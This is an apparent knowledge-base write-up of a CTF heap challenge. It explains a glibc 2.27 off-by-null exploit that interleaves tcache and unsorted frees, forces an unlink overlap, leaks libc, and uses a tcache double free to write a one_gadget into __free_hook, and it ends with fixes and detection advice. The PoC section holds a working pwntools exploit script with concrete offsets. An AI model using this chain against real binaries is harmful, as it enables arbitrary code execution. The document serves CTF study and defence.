---
id: binary-pwn-heap-nullbyte-unsorted-tcache-stash-unlink-overlap-dup-freehook-onegadget
title: 定长 0x100 堆块 null-byte-one：交错 free 形成 7 进 tcache 3 进 unsorted，借 tcache 预填充残留的 unsorted fd/bk 通过 unlink 检查合并重叠，双指针 tcache dup 打 __free_hook one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: nullbyte-unsorted-tcache-stash-unlink-overlap-tcache-dup-freehook-onegadget
tags:
- pwn
- heap
- tcache
- unsorted-bin
- null-byte-one
- off-by-null
- unlink
- glibc-2.27
- free-hook
- one-gadget
- full-relro
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1357
  verified_at: '2026-12-17T10:48:16+08:00'
  notes: 已对照原文与 exp 逐项核对：交错 free 顺序（7 进 tcache / 0,2,4 进 unsorted，H<->4<->2<->0 链表）、第 8/9 次 create 的取块与 null-byte-one 清 PREV_INUSE、delete(0..4)+delete(6)+delete(5) 触发向后合并 unlink、show(8) 泄 main_arena、切割同址双指针 tcache dup 与 __free_hook one_gadget 偏移（4111520/4118760/0x4f322）均与原文一致；修正 null-byte-one 写入点描述的措辞（chunk 固定 0x100，请求 0xf8/0xf0）；原文未写受影响版本（仅 libc 运行环境），affected_versions 保持省略；无来源字段/URL/比赛名；未在本机复跑 PoC。
url: /docs/binary/pwn/heap/binary-pwn-heap-nullbyte-unsorted-tcache-stash-unlink-overlap-dup-freehook-onegadget/
draft: false
kb_aliases:
- easy_heap
- 定长堆块 null-byte-one
- tcache unsorted 预填充
- tcache stashing 泄露 libc
- unsorted 残留链表指针过 unlink
- unsorted 三块链表 unlink 检查
- 双指针 tcache dup
- free_hook one_gadget
- Full RELRO 改 free_hook
---

## 一句话结论

在 chunk 大小固定为 0x100（请求 0xf8/0xf0）且只有 null-byte-one（写入函数在 `buf[size]` 补 `\0`）的堆题里，没法靠伪造 chunk 大小做常规 overlapping；改为先把 10 个块交错 free（7 个进 tcache，0/2/4 三块按顺序进 unsorted bin），把 tcache 取空后从 unsorted bin 分配时，glibc 会把剩余同尺寸的 unsorted 块塞进 tcache 并保留它们原来的 unsorted fd/bk 链表指针；取回其中一块时用 null-byte-one 清掉下一块的 PREV_INUSE，再 free 下一块触发向后合并——unlink 的对象正是仍在 tcache 里、fd/bk 恰好指回自己的块（`FD->bk == P && BK->fd == P` 天然成立），合并出 0x200 unsorted 块并泄露 libc；再切割分配让两个 slot 指向同一物理块，制造 double free → tcache dup → 改 fd 为 `__free_hook` → 写 one_gadget，绕过 Full RELRO 拿 shell。

## 原理

- **固定 chunk 的限制与 null-byte-one 写入点**：create 分配的 chunk 固定为 0x100（原文称所分配堆块固定 0x100 不可更改；exp 中请求 0xf8/0xf0 均落到 0x100 chunk）。读入函数逐字节读到换行、`\0` 或长度上限后执行 `a1[v3] = 0; a1[a2] = 0;`——第二次写固定落在用户区外一字节：请求 0xf8 时落在下一块 size 的低字节（`0x101 → 0x100`，清 PREV_INUSE），请求 0xf0 时落在下一块 prev_size 的低字节。所有块大小相同，无法伪造 size 做经典 overlapping。
- **7 进 tcache、3 进 unsorted 的交错 free**：glibc 2.27 的 tcache 每个 size 最多缓存 7 块。按 `delete(1); delete(3); delete(5..9)` 先填满 7 个 tcache 槽，再 `delete(0); delete(2); delete(4)`，后三块走正常 free 路径进 unsorted bin；相邻的 1、3 号块在 tcache 中不会被合并，所以 0/2/4 三块保持独立，并按插入顺序组成 unsorted 双向链表 `H ↔ 4 ↔ 2 ↔ 0 ↔ H`（0.bk=2，2.bk=4，4.bk=H=main_arena）。顺序必需：unlink 时要求被 unlink 块的 fd 侧与 bk 侧都指回它自己。
- **从 unsorted 分配时 tcache 被预填充且残留链表指针**：7 次 create 取空 tcache 后，连续 `create(0xf0)` 与 `create(0xf8)`：malloc 处理 unsorted bin 中精确匹配的块时，会把同尺寸的剩余 unsorted 块放进 tcache（tcache_put 只改写 `user[0]` 作为 tcache next，`user[8]` 的 unsorted bk 原样保留），并对每一块调用 `set_inuse_bit_at_offset` 把其下一块 PREV_INUSE 置位。按原文堆快照：第 8 次 create 取走 4 号块（其 user[1] 残留 main_arena 指针，user[0]=2 号块），第 9 次 `create(0xf8)` 从 tcache 取走 2 号块（user[0]=0 号块，user[1]=4 号块），0 号块仍在 tcache（user[0]=0，user[1]=2 号块）。
  - 注：不同 libc 版本的 unsorted→tcache 预填充实现（如 return_cached 先把 victim 也 tcache_put 再 tcache_get，或旧式 stash 后直接返回 victim）会改变取回哪一块，需在目标 libc 上以调试堆布局为准，原理不变。
- **n-b-o 清 PREV_INUSE，unlink 过检查**：第 9 次 `create(0xf8)` 的 `a1[0xf8]=0` 把 2 号块的下一块（3 号块，`0x101 → 0x100`）的 PREV_INUSE 清掉；3 号块的 prev_size 早在 free(2) 时被 set_foot 写成 0x100。随后 `delete(0..4)`、`delete(6)` 把 tcache 填满（此前 tcache 已残留 1 块，只需再填 6 块），最后 `delete(5)` 释放 3 号块：prev_inuse=0 → 按 prev_size=0x100 回退到 2 号块并 unlink：
  - `chunksize(P) == prev_size(next_chunk(P))`：P=2 号块 0x100，next_chunk=3 号块 prev_size=0x100，通过；
  - `FD->bk == P && BK->fd == P`：P=2 号块的 fd/bk 仍是 unsorted 链表残留值——0 号块（bk 仍为 2 号块）与 4 号块（fd 仍为 2 号块）；4 号块被第 8 次 create 返回后从未写过 user[0]，0 号块在 tcache 中只被改写 next（user[0]），bk 未动 → 检查成立。
  - unlink 后 2 号块与 3 号块合并成 0x200 unsorted 大块（fd=bk=main_arena），而 slot8 仍指向 2 号块 → `show(8)` 读出 libc 指针。
  - **为什么成立**：tcache_put 覆盖 `user[0]`（next）但保留 `user[8]`（原 unsorted bk），unsorted 三块链表又互相指回；这等于免费提供了 unlink 需要的 FD->bk==P、BK->fd==P 自洽结构，精确的 free 顺序负责摆出这个结构。
- **切割造双指针 → tcache dup**：取空 tcache 7 块后，第 8 次 `create(0xf0)` 在 unsorted 中把 0x200 块切割（返回 2 号块起始的 0x100 块，余 0x100 留在 unsorted），于是原 slot8 与新 slot9 同时指向 2 号块。`delete(8)`、`delete(9)` 对同一地址 free 两次；glibc 2.27 的 tcache 无 key、无 double-free 检查，2 号块以自环形式挂进 tcache。
- **毒化 `__free_hook`（Full RELRO 绕过）**：三次 `create(0xf0)`——第 1 次返回 2 号块并写入 `p64(__free_hook)` 覆盖其 tcache next；第 2 次再返回 2 号块，tcache 头此时被读成 `__free_hook`；第 3 次 malloc 返回 `__free_hook` 并写入 one_gadget。最后 free 任意块触发 `__free_hook` → one_gadget。程序开了 Full RELRO 改不了 GOT，所以打 `__free_hook`。

## 触发条件

- glibc 2.27 级 tcache：无 key、无 double-free 检查、tcache_put 只改写 next、无 safe-linking，且 malloc 在 unsorted bin 精确匹配时会把剩余同尺寸块放入 tcache。
- 只能申请固定大小（如 0xf8 → 0x100 chunk），写函数在固定偏移 `a[size]` 多写一个 `\0`（null-byte-one）。
- 菜单提供 add/free/show（至少 10 个 slot）；能控制 free 顺序并知道 tcache 7 块上限。
- 已知 libc 版本的 main_arena、`__free_hook` 与 one_gadget 偏移。

## 利用步骤

1. 申请 10 个 0xf8 块（chunk 0..9，均 0x100）。
2. 交错 free：`delete(1); delete(3); for i in 5..9: delete(i)`（7 块填满 tcache，链 9→8→7→6→5→3→1），再 `delete(0); delete(2); delete(4)`（3 块进 unsorted，链表 H↔4↔2↔0）。
3. 7 次 `create(0xf0)` 取空 tcache（0xf0 的补零只落在下一块 prev_size 低字节，不破坏 size）。第 8 次 `create(0xf0)` 从 unsorted 分配，剩余 unsorted 块进 tcache（tcache 还剩 2 块：0 号与 2 号）。
4. 第 9 次 `create(0xf8)`：从 tcache 取出 2 号块并写 `a1[0xf8]=0`，把 3 号块 size 从 0x101 清成 0x100（PREV_INUSE=0）。
5. `for i in 0..4: delete(i)`、`delete(6)` 把 tcache 填满（残留 1 块 + 6 块 = 7），`delete(5)` 释放 3 号块触发向后合并 + unlink 2 号块，得到 0x200 unsorted 块；slot8 仍指向 2 号块。
6. `show(8)` 读 2 号块 fd（main_arena 指针）→ 减偏移得 libc base；`__free_hook` 与 one_gadget 按 libc 计算。
7. 7 次 `create(0xf0)` 取空 tcache；第 8 次 `create(0xf0)` 切割 0x200 unsorted 块，返回 2 号块，slot9 与 slot8 同址。
8. `delete(0)` 空出一个 slot 并往 tcache 里放 1 块；`delete(8)`、`delete(9)` 对 2 号块 double free → tcache 自环。
9. 三次 `create(0xf0)`：第 1 次写 `p64(__free_hook)` 改 next；第 2 次取回 2 号块后 tcache 头变成 `__free_hook`；第 3 次返回 `__free_hook` 并写入 `p64(one_gadget)`。
10. `delete(1)` 触发 free → one_gadget → shell。

## PoC

```python
# 精简自原文 exp（pwntools；菜单 1=create 2=delete 3=show）
for i in range(10):
    create(0xf8, b'A' * 0xf0)

delete(1); delete(3)
for i in range(5, 10): delete(i)      # 7 块进 tcache
delete(0); delete(2); delete(4)        # 3 块进 unsorted：H<->4<->2<->0

for i in range(7):
    create(0xf0, b'\n')                # 取空 tcache
create(0xf0, b'\n')                    # unsorted 分配，剩余块进 tcache
create(0xf8, b'\n')                    # 取 2 号块，null-byte-one 清 3 号块 PREV_INUSE

for i in range(5): delete(i)
delete(6)                              # tcache 满（残留 1 + 6）
delete(5)                              # free 3 号块 -> 向后合并 unlink 2 号块，得 0x200 unsorted

show(8)                                # 泄露 main_arena
data = u64(p.recv(6).ljust(8, b'\x00'))
libc_base = data - 4111520             # 按题目 libc 核对偏移
free_hook = libc_base + 4118760
one_gadget = libc_base + 0x4f322

for i in range(7):
    create(0xf0, b'\n')                # 取空 tcache
create(0xf0, b'\n')                    # 切 0x200 unsorted -> 2 号块，slot9 与 slot8 同址

delete(0)                              # 空出 slot 并向 tcache 放 1 块
delete(8); delete(9)                   # 同一块 free 两次 -> tcache dup 自环
create(0xf0, p64(free_hook))           # 改 tcache next
create(0xf0, p64(free_hook))
create(0xf0, p64(one_gadget))          # malloc 返回 __free_hook，写 one_gadget

delete(1)                              # 触发 -> shell
p.interactive()
```

> 偏移：`4111520`（main_arena 泄露点）与 `4118760`（`__free_hook`）为原文所用 libc 的数值，需按目标 libc 重算；one_gadget 0x4f322 对应 libc 2.27。

## 变体与关联

- 同源第二题（size 可控 + strcpy off-by-one，大-小-大夹心布局伪造 prev_size 直接 unlink unsorted 块）：[[binary-pwn-heap-strcpy-offbyone-sandwich-prevsize-unlink-unsorted-leak-tcache-dup-mallochook-onegadget]]。
- 同族 off-by-null 链：[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]（≤2.28 prev_size 伪造）、[[binary-pwn-heap-smallcontainer-offby-null-unlink-overlap-tcache-freehook]]、[[binary-pwn-heap-glibc231-offby-null-no-uaf-overlap-tcache-freehook]]、[[binary-pwn-heap-offby-null-sandwich-overlap-recut-double-free-tcache-freehook]]。
- unsorted→tcache 预填充（tcache stashing）本身也是 [[binary-pwn-heap-tcache-stashing-unlink-plus-tcache-perthread-entries]]、[[binary-pwn-heap-house-of-botcake-second-poisoning-io-leak-freehook]] 等手法的基础。
- 边界：glibc ≥2.29 tcache 引入 key（重复 free 报 `free(): double free detected in tcache 2`）；≥2.32 有 safe-linking（fd 需异或）；≥2.34 移除 `__free_hook`；不同 libc 的 unsorted 预填充取回顺序不同，需按实际堆布局调整步序。

## 检测与防御

- 修复：定长读入后不要把终止符写到 `a[size]`（应为 `if (n < size) buf[n] = 0`）；申请大小与写入边界严格一致。
- 加固：升级 glibc ≥2.29（tcache key）、≥2.32（safe-linking）、≥2.34（移除 hooks）；Full RELRO/PIE/Canary 只提高门槛不能阻止本链（打 `__free_hook` 本就绕开 GOT）。
- 检测：同一 chunk 同时被程序 slot 与 tcache/unsorted 引用；tcache next 指向 libc 地址；同一地址被连续 free 两次；`free(): double free detected in tcache` 报错。
